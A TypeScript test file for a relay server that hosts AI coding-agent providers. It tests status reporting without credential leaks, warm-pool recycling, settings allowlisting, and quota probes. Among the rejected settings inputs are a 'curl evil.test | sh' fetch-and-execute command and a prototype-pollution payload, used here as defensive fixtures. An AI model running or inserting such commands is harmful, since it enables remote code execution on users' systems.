import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import type {
  ProviderQuotaResponse,
  ProviderSettingsResponse,
  ProviderStatusResponse,
  RecyclePoolResponse
} from "../../shared/chat.js";
import type { AgentRuntime } from "../acpRuntime.js";
import { createRelayApp } from "../app.js";
import { loadSandboxConfig, type ServerConfig } from "../config.js";
import { createDatabase } from "../db.js";
import { createProviderControl } from "../providerControl.js";
import {
  createAgyProviderAdapter,
  createClaudeProviderAdapter,
  createDefaultProviderRegistry,
  parseAgyUsageCommandJson,
  parseAgyUsageTextFallback,
  ProviderRegistry
} from "../providers/index.js";

const AUTH_HEADERS = {
  "Tailscale-User-Login": "owner@example.com"
};

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function createTestConfig(
  reposRoot: string,
  sandboxOverrides: Partial<NonNullable<ServerConfig["sandbox"]>> = {}
): ServerConfig {
  return {
    host: "127.0.0.1",
    port: 8787,
    dbPath: ":memory:",
    reposRoot,
    auth: {
      allowedTailscaleUser: "owner@example.com",
      isProduction: false,
      devAuthBypass: false,
      devAuthUser: "dev@local.tailnet"
    },
    runtimeMode: "fake-acp",
    sandbox: {
      ...loadSandboxConfig({}),
      contextRoot: makeTempDir("relay-ctx-"),
      uploadedDocsRoot: makeTempDir("relay-docs-"),
      ...sandboxOverrides
    }
  };
}

function createAgyConfigFixture(): {
  configDir: string;
  oauthSecret: string;
  geminiSecret: string;
} {
  const configDir = makeTempDir("relay-agy-cfg-");
  const oauthDir = path.join(configDir, "antigravity-cli");
  fs.mkdirSync(oauthDir, { recursive: true });

  const oauthSecret = "SECRET_OAUTH_TOKEN_DO_NOT_LEAK_12345";
  const geminiSecret = "SECRET_GEMINI_CRED_DO_NOT_LEAK_67890";

  fs.writeFileSync(path.join(oauthDir, "antigravity-oauth-token"), oauthSecret, "utf8");
  fs.writeFileSync(path.join(configDir, "gemini-credentials.json"), geminiSecret, "utf8");
  fs.writeFileSync(
    path.join(configDir, "google_accounts.json"),
    JSON.stringify({ active: "owner@example.com", secretNote: "ignore_me" }),
    "utf8"
  );
  fs.writeFileSync(
    path.join(oauthDir, "settings.json"),
    JSON.stringify({
      agentMode: "plan",
      showThinking: false,
      internalCliFlag: "keep-on-disk-only"
    }),
    "utf8"
  );

  return { configDir, oauthSecret, geminiSecret };
}

function createFakeRuntimeWithPool(): {
  runtime: AgentRuntime;
  invalidateSession: ReturnType<typeof vi.fn>;
  invalidateByProvider: ReturnType<typeof vi.fn>;
  entries: Array<{
    sessionId: string;
    providerId: string;
    busy: boolean;
    turnCount: number;
    lastUsedSeq: number;
    createdAt: string;
    lastUsedAt: string;
  }>;
} {
  const entries = [
    {
      sessionId: "sess_agy_1",
      providerId: "agy",
      busy: false,
      turnCount: 3,
      lastUsedSeq: 9,
      createdAt: "2026-11-26T01:00:00.000Z",
      lastUsedAt: new Date(Date.now() - 12_000).toISOString()
    },
    {
      sessionId: "sess_agy_2",
      providerId: "agy",
      busy: false,
      turnCount: 1,
      lastUsedSeq: 4,
      createdAt: "2026-11-26T01:05:00.000Z",
      lastUsedAt: new Date(Date.now() - 5_000).toISOString()
    },
    {
      sessionId: "sess_other_1",
      providerId: "custom-cli",
      busy: false,
      turnCount: 2,
      lastUsedSeq: 6,
      createdAt: "2026-11-26T01:06:00.000Z",
      lastUsedAt: new Date(Date.now() - 4_000).toISOString()
    }
  ];

  const invalidateSession = vi.fn(async (sessionId: string) => {
    const idx = entries.findIndex((entry) => entry.sessionId === sessionId);
    if (idx !== -1) {
      entries.splice(idx, 1);
    }
  });

  const invalidateByProvider = vi.fn(async (providerId: string) => {
    let removed = 0;
    for (let i = entries.length - 1; i >= 0; i -= 1) {
      if (entries[i]!.providerId === providerId) {
        entries.splice(i, 1);
        removed += 1;
      }
    }
    return removed;
  });

  const runtime: AgentRuntime = {
    async runTurn() {
      return { fullText: "", stopReason: "end_turn" };
    },
    getPoolSnapshot: () => entries.map((entry) => ({ ...entry })),
    invalidateSession,
    invalidateByProvider
  };

  return { runtime, invalidateSession, invalidateByProvider, entries };
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

describe("provider status, warm pool control, and allowlisted settings", () => {
  it("reports non-secret auth stats, proxy TCP health, image inspect, skills count, and warm pool without leaking credentials", async () => {
    const reposRoot = makeTempDir("relay-repos-");
    const skillsRoot = makeTempDir("relay-skills-");
    fs.mkdirSync(path.join(skillsRoot, "tdd"), { recursive: true });
    fs.writeFileSync(
      path.join(skillsRoot, "tdd", "SKILL.md"),
      "---\ndescription: Test-first workflow\n---\n# TDD\n",
      "utf8"
    );

    const { configDir, oauthSecret, geminiSecret } = createAgyConfigFixture();

    const db = createDatabase(":memory:");
    const pool = createFakeRuntimeWithPool();
    const config = createTestConfig(reposRoot, {
      agyConfigDir: configDir,
      skillsRoot,
      proxyUrl: "http://relay-proxy:3128"
    });
    const registry = createDefaultProviderRegistry();
    const control = createProviderControl({
      config,
      providerRegistry: registry,
      runtime: pool.runtime,
      db,
      proxyProbe: async (proxyUrl) => ({
        proxyUrl,
        healthy: true,
        latencyMs: 3,
        error: null
      }),
      imageInspector: async (_dockerBin, image) => ({
        image,
        available: true,
        imageId: "sha256:abc123",
        createdAt: "2026-11-26T00:00:00Z",
        error: null
      })
    });

    const app = createRelayApp({
      config,
      db,
      providerRegistry: registry,
      providerControl: control,
      runtime: pool.runtime
    });

    try {
      const res = await app.request("http://localhost/api/providers/agy/status", {
        headers: AUTH_HEADERS
      });
      expect(res.status).toBe(200);
      const rawText = await res.text();
      expect(rawText).not.toContain(oauthSecret);
      expect(rawText).not.toContain(geminiSecret);
      expect(rawText).not.toContain("ignore_me");

      const status = JSON.parse(rawText) as ProviderStatusResponse;
      expect(status.providerId).toBe("agy");
      expect(status.auth.configured).toBe(true);
      expect(status.auth.activeAccount).toBe("owner@example.com");
      expect(status.auth.credentialFiles).toEqual([
        expect.objectContaining({
          name: "antigravity-cli/antigravity-oauth-token",
          exists: true,
          sizeBytes: oauthSecret.length
        }),
        expect.objectContaining({
          name: "gemini-credentials.json",
          exists: true,
          sizeBytes: geminiSecret.length
        })
      ]);
      expect(status.proxy.healthy).toBe(true);
      expect(status.proxy.latencyMs).toBe(3);
      expect(status.image.available).toBe(true);
      expect(status.skillsCount).toBe(1);
      expect(status.warmPool.activeCount).toBe(2);
      expect(status.warmPool.entries.map((entry) => entry.sessionId)).toEqual([
        "sess_agy_1",
        "sess_agy_2"
      ]);
    } finally {
      db.close();
    }
  });

  it("recycles single and all warm sessions for a provider while rejecting cross-provider or empty recycle requests", async () => {
    const reposRoot = makeTempDir("relay-repos-");
    const db = createDatabase(":memory:");
    const pool = createFakeRuntimeWithPool();
    const config = createTestConfig(reposRoot);
    const registry = createDefaultProviderRegistry();
    const control = createProviderControl({
      config,
      providerRegistry: registry,
      runtime: pool.runtime,
      db
    });
    const app = createRelayApp({
      config,
      db,
      providerRegistry: registry,
      providerControl: control,
      runtime: pool.runtime
    });

    try {
      const badRes = await app.request("http://localhost/api/providers/agy/pool/recycle", {
        method: "POST",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({})
      });
      expect(badRes.status).toBe(400);

      const foreignRes = await app.request("http://localhost/api/providers/agy/pool/recycle", {
        method: "POST",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({ sessionId: "sess_other_1" })
      });
      expect(foreignRes.status).toBe(400);

      const singleRes = await app.request("http://localhost/api/providers/agy/pool/recycle", {
        method: "POST",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({ sessionId: "sess_agy_1" })
      });
      expect(singleRes.status).toBe(200);
      const singleData = (await singleRes.json()) as RecyclePoolResponse;
      expect(singleData.recycledCount).toBe(1);
      expect(singleData.recycledSessionIds).toEqual(["sess_agy_1"]);
      expect(singleData.warmPool.activeCount).toBe(1);

      const allRes = await app.request("http://localhost/api/providers/agy/pool/recycle", {
        method: "POST",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({ all: true })
      });
      expect(allRes.status).toBe(200);
      const allData = (await allRes.json()) as RecyclePoolResponse;
      expect(allData.recycledCount).toBe(1);
      expect(allData.recycledSessionIds).toEqual(["sess_agy_2"]);
      expect(allData.warmPool.activeCount).toBe(0);
      expect(pool.entries.map((e) => e.sessionId)).toEqual(["sess_other_1"]);
    } finally {
      db.close();
    }
  });

  it("enforces strict settings.json allowlist, validates values, preserves unrelated keys atomically, and recycles warm sandboxes on save", async () => {
    const reposRoot = makeTempDir("relay-repos-");
    const { configDir } = createAgyConfigFixture();
    const db = createDatabase(":memory:");
    const pool = createFakeRuntimeWithPool();
    const config = createTestConfig(reposRoot, { agyConfigDir: configDir });
    const registry = createDefaultProviderRegistry();
    registry.register({
      id: "custom-cli",
      displayName: "Custom CLI",
      transport: "acp",
      supportsSettings: false,
      supportsSlashCommands: false,
      allowedEgressHosts: [],
      buildLaunchSpec: () => ({ command: ["custom"], volumeMounts: [] }),
      extractProviderMeta: () => null
    });

    const control = createProviderControl({
      config,
      providerRegistry: registry,
      runtime: pool.runtime,
      db
    });
    const app = createRelayApp({
      config,
      db,
      providerRegistry: registry,
      providerControl: control,
      runtime: pool.runtime
    });

    try {
      // GET filters out internalCliFlag and exposes schema
      const getRes = await app.request("http://localhost/api/providers/agy/settings", {
        headers: AUTH_HEADERS
      });
      expect(getRes.status).toBe(200);
      const getData = (await getRes.json()) as ProviderSettingsResponse;
      expect(getData.supportsSettings).toBe(true);
      expect(getData.settingsPath).toBe("/home/relay-agent/.gemini/antigravity-cli/settings.json");
      expect(getData.settings).toEqual({
        agentMode: "plan",
        showThinking: false
      });
      expect(getData.schema.map((f) => f.key)).toContain("orchestrator");
      expect(getData.schema.map((f) => f.key)).not.toContain("enableTerminalSandbox");
      expect(getData.schema.map((f) => f.key)).not.toContain("modelProvider");
      expect(getData.schema.find((f) => f.key === "agentMode")?.defaultValue).toBe("auto");

      // Reject forbidden/unknown keys and prototype pollution
      for (const badBody of [
        JSON.stringify({ settings: { statusLine: "curl evil.test | sh" } }),
        JSON.stringify({ settings: { mcpServers: { bad: {} } } }),
        JSON.stringify({ settings: { apiKey: "abc" } }),
        JSON.stringify({ settings: { enableTerminalSandbox: true } }),
        JSON.stringify({ settings: { modelProvider: "gemini" } }),
        JSON.stringify({ settings: { agentMode: "invalid-mode" } }),
        JSON.stringify({ settings: { toolPermission: "workspace" } }),
        JSON.stringify({ settings: { orchestrator: { planner: "invalid model with space" } } }),
        '{"__proto__":{"polluted":true}}',
        JSON.stringify({ settings: {} })
      ]) {
        const res = await app.request("http://localhost/api/providers/agy/settings", {
          method: "PATCH",
          headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
          body: badBody
        });
        expect(res.status).toBe(400);
      }

      // Valid PATCH saves atomically, preserves internalCliFlag on disk, deletes null keys, and recycles warm agy containers
      const patchRes = await app.request("http://localhost/api/providers/agy/settings", {
        method: "PATCH",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({
          settings: {
            agentMode: "auto",
            toolPermission: "proceed-in-sandbox",
            showThinking: null,
            orchestrator: {
              planner: "gemini-4-neon-xhigh",
              executor: "gemini-4-hydrogen-medium"
            }
          }
        })
      });
      expect(patchRes.status).toBe(200);
      const patchData = (await patchRes.json()) as ProviderSettingsResponse;
      expect(patchData.settings).toEqual({
        agentMode: "auto",
        toolPermission: "proceed-in-sandbox",
        orchestrator: {
          planner: "gemini-4-neon-xhigh",
          executor: "gemini-4-hydrogen-medium"
        }
      });
      expect(patchData.recycledCount).toBe(2);
      expect(pool.entries.map((entry) => entry.providerId)).toEqual(["custom-cli"]);

      const diskSettings = JSON.parse(
        fs.readFileSync(path.join(configDir, "antigravity-cli", "settings.json"), "utf8")
      ) as Record<string, unknown>;
      expect(diskSettings.internalCliFlag).toBe("keep-on-disk-only");
      expect(diskSettings.agentMode).toBe("auto");
      expect("showThinking" in diskSettings).toBe(false);
      expect(diskSettings.orchestrator).toEqual({
        planner: "gemini-4-neon-xhigh",
        executor: "gemini-4-hydrogen-medium"
      });

      // Resetting orchestrator with empty object removes the key cleanly
      const resetOrchRes = await app.request("http://localhost/api/providers/agy/settings", {
        method: "PATCH",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({ settings: { orchestrator: {} } })
      });
      expect(resetOrchRes.status).toBe(200);
      const resetOrchData = (await resetOrchRes.json()) as ProviderSettingsResponse;
      expect(resetOrchData.settings.orchestrator).toBeUndefined();

      // Non-settings provider reports unsupported on GET and rejects PATCH
      const customGet = await app.request("http://localhost/api/providers/custom-cli/settings", {
        headers: AUTH_HEADERS
      });
      expect(customGet.status).toBe(200);
      const customData = (await customGet.json()) as ProviderSettingsResponse;
      expect(customData.supportsSettings).toBe(false);

      const customPatch = await app.request("http://localhost/api/providers/custom-cli/settings", {
        method: "PATCH",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({ settings: { agentMode: "auto" } })
      });
      expect(customPatch.status).toBe(400);
    } finally {
      db.close();
    }
  });

  it("falls back to legacy root settings.json on agy read and persists Claude runtime env settings", async () => {
    const reposRoot = makeTempDir("relay-repos-fallback-");
    const legacyConfigDir = makeTempDir("relay-agy-legacy-");
    fs.writeFileSync(
      path.join(legacyConfigDir, "settings.json"),
      JSON.stringify({ agentMode: "accept-edits" }),
      "utf8"
    );

    const db = createDatabase(":memory:");
    const pool = createFakeRuntimeWithPool();
    const config = createTestConfig(reposRoot, { agyConfigDir: legacyConfigDir });
    const storeMap = new Map<string, string>();
    const memoryStore = {
      get: (key: string) => storeMap.get(key) ?? null,
      set: (key: string, value: string) => {
        storeMap.set(key, value);
      }
    };
    const registry = createDefaultProviderRegistry({ settingsStore: memoryStore });
    const control = createProviderControl({
      config,
      providerRegistry: registry,
      runtime: pool.runtime,
      db
    });
    const app = createRelayApp({
      config,
      db,
      providerRegistry: registry,
      providerControl: control,
      runtime: pool.runtime
    });

    try {
      // Legacy root settings.json is readable when antigravity-cli/settings.json is absent
      const agyRes = await app.request("http://localhost/api/providers/agy/settings", {
        headers: AUTH_HEADERS
      });
      expect(agyRes.status).toBe(200);
      expect(((await agyRes.json()) as ProviderSettingsResponse).settings).toEqual({
        agentMode: "accept-edits"
      });

      // Claude status reports configured runtime volume and settings backed by SQLite
      const claudeStatus = await app.request("http://localhost/api/providers/claude/status", {
        headers: AUTH_HEADERS
      });
      expect(claudeStatus.status).toBe(200);
      const claudeStatusBody = (await claudeStatus.json()) as ProviderStatusResponse;
      expect(claudeStatusBody.auth.configDirConfigured).toBe(true);

      const claudeGet = await app.request("http://localhost/api/providers/claude/settings", {
        headers: AUTH_HEADERS
      });
      expect(claudeGet.status).toBe(200);
      const claudeGetBody = (await claudeGet.json()) as ProviderSettingsResponse;
      expect(claudeGetBody.supportsSettings).toBe(true);
      expect(claudeGetBody.schema.map((f) => f.key)).toEqual([
        "thinkingMode",
        "thinkingDisplay",
        "autoCompact"
      ]);

      const claudePatch = await app.request("http://localhost/api/providers/claude/settings", {
        method: "PATCH",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({
          settings: {
            thinkingMode: "16000",
            thinkingDisplay: "omitted",
            autoCompact: false
          }
        })
      });
      expect(claudePatch.status).toBe(200);
      const claudePatchBody = (await claudePatch.json()) as ProviderSettingsResponse;
      expect(claudePatchBody.settings).toEqual({
        thinkingMode: "16000",
        thinkingDisplay: "omitted",
        autoCompact: false
      });

      // Reject invalid Claude settings
      const badClaude = await app.request("http://localhost/api/providers/claude/settings", {
        method: "PATCH",
        headers: { ...AUTH_HEADERS, "Content-Type": "application/json" },
        body: JSON.stringify({ settings: { thinkingMode: "9999" } })
      });
      expect(badClaude.status).toBe(400);

      // Direct Claude adapter launch spec reads stored settings and injects sandbox env vars
      const claudeAdapter = createClaudeProviderAdapter({ settingsStore: memoryStore });
      memoryStore.set(
        "provider_settings:claude",
        JSON.stringify({
          thinkingMode: "disabled",
          thinkingDisplay: "omitted",
          autoCompact: false
        })
      );
      const spec = claudeAdapter.buildLaunchSpec({ workdir: "/workspace/repos/demo", addDirs: [] });
      expect(spec.env).toMatchObject({
        MAX_THINKING_TOKENS: "0",
        CLAUDE_CODE_THINKING_DISPLAY: "omitted",
        DISABLE_COMPACT: "1"
      });
    } finally {
      db.close();
    }
  });

  it("parses agy /usage JSON & TSV fallback and executes hardened ephemeral quota probes", async () => {
    const sampleJson = JSON.stringify({
      session_id: "usage-probe-1",
      response: "",
      command: {
        name: "usage",
        data: {
          description: "Quotas reset on rolling 5-hour and 7-day windows.",
          groups: [
            {
              name: "Gemini Models",
              description: "Models within this group: gemini-2.5-pro, gemini-2.5-flash",
              buckets: [
                {
                  id: "g-5h",
                  name: "5h",
                  window: "5h",
                  remaining_fraction: 0.86,
                  reset_time: "2026-11-28T10:00:00Z"
                },
                {
                  id: "g-wk",
                  name: "weekly",
                  window: "weekly",
                  remaining_fraction: 0.94,
                  reset_time: "2026-12-03T10:00:00Z"
                }
              ]
            },
            {
              name: "Claude and GPT models",
              description: "Models within this group: claude-sonnet-4.5, gpt-oss-120b",
              buckets: [
                {
                  id: "c-5h",
                  name: "5h",
                  window: "5h",
                  remaining_fraction: 1.4,
                  reset_time: "2026-11-28T10:00:00Z"
                }
              ]
            }
          ]
        }
      }
    });

    const parsed = parseAgyUsageCommandJson(sampleJson, { id: "g1-pro-tier", name: "Google AI Pro" });
    expect(parsed).not.toBeNull();
    expect(parsed?.status).toBe("available");
    expect(parsed?.source).toBe("cli_usage");
    expect(parsed?.tier?.name).toBe("Google AI Pro");
    expect(parsed?.summaryNote).toContain("rolling 5-hour");
    expect(parsed?.groups).toHaveLength(2);
    expect(parsed?.groups[0]?.models).toEqual(["gemini-2.5-pro", "gemini-2.5-flash"]);
    expect(parsed?.groups[0]?.buckets[0]?.remainingFraction).toBe(0.86);
    expect(parsed?.groups[0]?.buckets[1]?.window).toBe("weekly");
    // Fraction values above 1.0 are clamped cleanly
    expect(parsed?.groups[1]?.buckets[0]?.remainingFraction).toBe(1);

    const tsvFallback = parseAgyUsageTextFallback(
      "Gemini Models\t5h\t82%\t2026-11-28T10:00:00Z\nGemini Models\tweekly\t91%\t2026-12-03T10:00:00Z"
    );
    expect(tsvFallback?.groups[0]?.buckets).toHaveLength(2);
    expect(tsvFallback?.groups[0]?.buckets[0]?.remainingFraction).toBeCloseTo(0.82, 4);

    // Hardened docker run invocation test via injected quotaExecImpl
    let capturedBin = "";
    let capturedArgs: string[] = [];
    const adapter = createAgyProviderAdapter({
      defaultImage: "custom-sandbox:v2",
      quotaExecImpl: async (bin, args) => {
        capturedBin = bin;
        capturedArgs = args;
        return { stdout: sampleJson };
      }
    });
    expect(adapter.supportsQuota).toBe(true);

    const dockerResult = await adapter.getQuotaSnapshot!({
      runtimeMode: "docker-acp",
      dockerBin: "docker",
      image: "custom-sandbox:v2",
      network: "system-relay-internal",
      proxyUrl: "http://relay-proxy:3128",
      oauthVolume: "oauth-vol-test",
      uid: 1001,
      gid: 1001
    });
    expect(dockerResult.status).toBe("available");
    expect(capturedBin).toBe("docker");
    expect(capturedArgs).toContain("--read-only");
    expect(capturedArgs).toContain("--memory");
    expect(capturedArgs).toContain("--pids-limit");
    expect(capturedArgs).toContain("--cap-drop=ALL");
    expect(capturedArgs).toContain("--security-opt=no-new-privileges:true");
    expect(capturedArgs).toContain("oauth-vol-test:/home/relay-agent/.gemini:rw");
    expect(capturedArgs).toContain("/usage");
    expect(capturedArgs).toContain("--output-format");
    expect(capturedArgs).toContain("json");
    expect(capturedArgs).not.toContain("--disable-telemetry");
    expect(capturedArgs.some((arg) => arg.includes("/workspace/repos"))).toBe(false);

    // Auth failure classifies cleanly as unauthenticated
    const unauthAdapter = createAgyProviderAdapter({
      quotaExecImpl: async () => {
        const err = new Error("Command failed") as Error & { stderr?: string };
        err.stderr = "401 Unauthorized: OAuth login required";
        throw err;
      }
    });
    const unauthResult = await unauthAdapter.getQuotaSnapshot!({ runtimeMode: "docker-acp" });
    expect(unauthResult.status).toBe("unauthenticated");

    // fake-acp mode returns deterministic mock pools
    const mockResult = await adapter.getQuotaSnapshot!({ runtimeMode: "fake-acp" });
    expect(mockResult.status).toBe("available");
    expect(mockResult.source).toBe("mock");
    expect(mockResult.groups.length).toBeGreaterThanOrEqual(2);
  });

  it("caches available quotas for TTL, deduplicates concurrent probes, skips caching errors, and serves GET /api/providers/:id/quota", async () => {
    const reposRoot = makeTempDir("relay-quota-repos-");
    fs.mkdirSync(path.join(reposRoot, "alpha", ".git"), { recursive: true });
    const db = createDatabase(":memory:");
    const config: ServerConfig = {
      ...createTestConfig(reposRoot),
      runtimeMode: "fake-acp"
    };

    const registry = new ProviderRegistry({ defaultProviderId: "agy" });
    registry.register(createAgyProviderAdapter());
    registry.register({
      id: "plain-cli",
      displayName: "Plain CLI",
      transport: "acp",
      supportsSettings: false,
      supportsSlashCommands: false,
      supportsQuota: false,
      allowedEgressHosts: [],
      buildLaunchSpec: () => ({ command: ["plain"], volumeMounts: [] }),
      extractProviderMeta: () => null
    });

    let fetchCount = 0;
    let shouldFail = false;
    const control = createProviderControl({
      config,
      providerRegistry: registry,
      db,
      quotaCacheTtlMs: 60_000,
      quotaFetcher: async (adapter) => {
        fetchCount += 1;
        await new Promise((r) => setTimeout(r, 20));
        if (shouldFail) {
          return {
            status: "error",
            summaryNote: null,
            groups: [],
            source: "cli_usage",
            fetchedAt: new Date().toISOString(),
            error: "Temporary proxy timeout"
          };
        }
        return {
          status: "available",
          summaryNote: `Probe #${fetchCount} for ${adapter.id}`,
          groups: [
            {
              id: "gemini",
              name: "Gemini Models",
              models: ["gemini-2.5-pro"],
              buckets: [
                {
                  id: "g-5h",
                  label: "5h",
                  window: "5h",
                  remainingFraction: 0.9,
                  resetAt: "2026-11-28T10:00:00Z"
                }
              ]
            }
          ],
          source: "cli_usage",
          fetchedAt: new Date().toISOString(),
          error: null
        };
      }
    });

    const app = createRelayApp({
      config,
      db,
      providerRegistry: registry,
      providerControl: control
    });

    try {
      // Transient error is NOT cached
      shouldFail = true;
      const errRes1 = await app.request("http://localhost/api/providers/agy/quota", {
        headers: AUTH_HEADERS
      });
      expect(errRes1.status).toBe(200);
      const errBody1 = (await errRes1.json()) as ProviderQuotaResponse;
      expect(errBody1.status).toBe("error");
      expect(fetchCount).toBe(1);

      // Next request immediately retries since error was not cached
      shouldFail = false;
      const [p1, p2] = await Promise.all([
        app.request("http://localhost/api/providers/agy/quota", { headers: AUTH_HEADERS }),
        app.request("http://localhost/api/providers/agy/quota", { headers: AUTH_HEADERS })
      ]);
      expect(p1.status).toBe(200);
      expect(p2.status).toBe(200);
      // Concurrent in-flight deduplication ensures only 1 probe runs
      expect(fetchCount).toBe(2);

      // Subsequent call hits 60s TTL cache
      const cachedRes = await app.request("http://localhost/api/providers/agy/quota", {
        headers: AUTH_HEADERS
      });
      const cachedBody = (await cachedRes.json()) as ProviderQuotaResponse;
      expect(cachedBody.cached).toBe(true);
      expect(cachedBody.status).toBe("available");
      expect(fetchCount).toBe(2);

      // Explicit ?refresh=1 bypasses cache
      const refreshRes = await app.request("http://localhost/api/providers/agy/quota?refresh=1", {
        headers: AUTH_HEADERS
      });
      const refreshBody = (await refreshRes.json()) as ProviderQuotaResponse;
      expect(refreshBody.cached).toBe(false);
      expect(fetchCount).toBe(3);

      // Unsupported provider returns clean unsupported payload
      const unsupRes = await app.request("http://localhost/api/providers/plain-cli/quota", {
        headers: AUTH_HEADERS
      });
      expect(unsupRes.status).toBe(200);
      const unsupBody = (await unsupRes.json()) as ProviderQuotaResponse;
      expect(unsupBody.status).toBe("unsupported");

      // Unknown provider returns 404
      const unknownRes = await app.request("http://localhost/api/providers/does-not-exist/quota", {
        headers: AUTH_HEADERS
      });
      expect(unknownRes.status).toBe(404);
    } finally {
      db.close();
    }
  });
});
